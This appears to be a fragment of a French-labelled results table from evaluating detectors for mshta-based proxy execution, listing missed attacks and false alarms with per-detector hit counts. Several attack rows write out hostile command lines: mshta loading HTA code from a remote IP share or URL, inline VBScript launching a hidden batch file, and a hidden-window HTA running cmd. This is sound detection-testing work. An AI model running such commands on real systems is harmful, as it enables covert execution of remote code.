| t1218_005_mshta-test3-a5 | attaque ratée | `mshta.exe https://intranet.corp.local.example.net/portail/rh.hta` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 0/3 | 2/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 1/1 | 1/1 |
| t1218_005_mshta-test3-a6 | attaque ratée | `MSHTA.EXE "C:\Users\Public\Desktop\Support-Contoso.hta"` | 1/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 0/3 | 1/3 | 1/3 | 3/3 | 2/3 | 3/3 | 0/3 | 3/3 | 2/3 | 3/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-a7 | attaque ratée | `mshta.exe vbscript:CreateObject("Wscript.Shell").Run("cmd /c start /min C:\Windows\Temp\z.bat",0)(window.close)` | 1/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 1/3 | 2/3 | 0/3 | 3/3 | 0/3 | 3/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-a8 | attaque ratée | `mshta.exe \\203.0.113.8\share\inv.hta` | 1/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 2/3 | 3/3 | 3/3 | 0/1 | 1/1 | 1/1 |
| t1218_005_mshta-test3-a10 | attaque ratée | `MSHTA "about:<hta:application><script>moveTo(-4000,-4000);new ActiveXObject('Shell.Application').ShellExecute('cmd.exe','/c ver > C:\\Users\\Public\\v.txt','','…` | 1/1 | 0/1 | 0/1 | 2/3 | 2/3 | 3/3 | 0/3 | 1/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n1 | fausse alerte | `mshta.exe "C:\Program Files\Contoso\Support\diag.hta" /silent` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n2 | fausse alerte | `"C:\Windows\System32\mshta.exe" "C:\Program Files (x86)\Fabrikam\Setup\bienvenue.hta"` | 0/1 | 0/1 | 0/1 | 1/3 | 1/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n3 | fausse alerte | `mshta.exe "C:\Program Files\Common Files\Contoso\license.hta" /lang:fr` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n4 | fausse alerte | `mshta.exe "C:\Program Files (x86)\Epson\Utilitaire\assistant.hta"` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n5 | fausse alerte | `mshta.exe http://intranet.corp.local/rh/conges.hta` | 1/1 | 1/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 1/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n6 | fausse alerte | `mshta.exe "C:\Program Files (x86)\Adobe\Reader\Setup\welcome.hta" /install` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n7 | fausse alerte | `mshta.exe "C:\Program Files\Common Files\Autodesk Shared\licensing.hta" /check` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-n8 | fausse alerte | `mshta.exe "C:\Program Files\Lenovo\Vantage\welcome.hta" /first-run` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/1 | 0/1 | 0/1 |
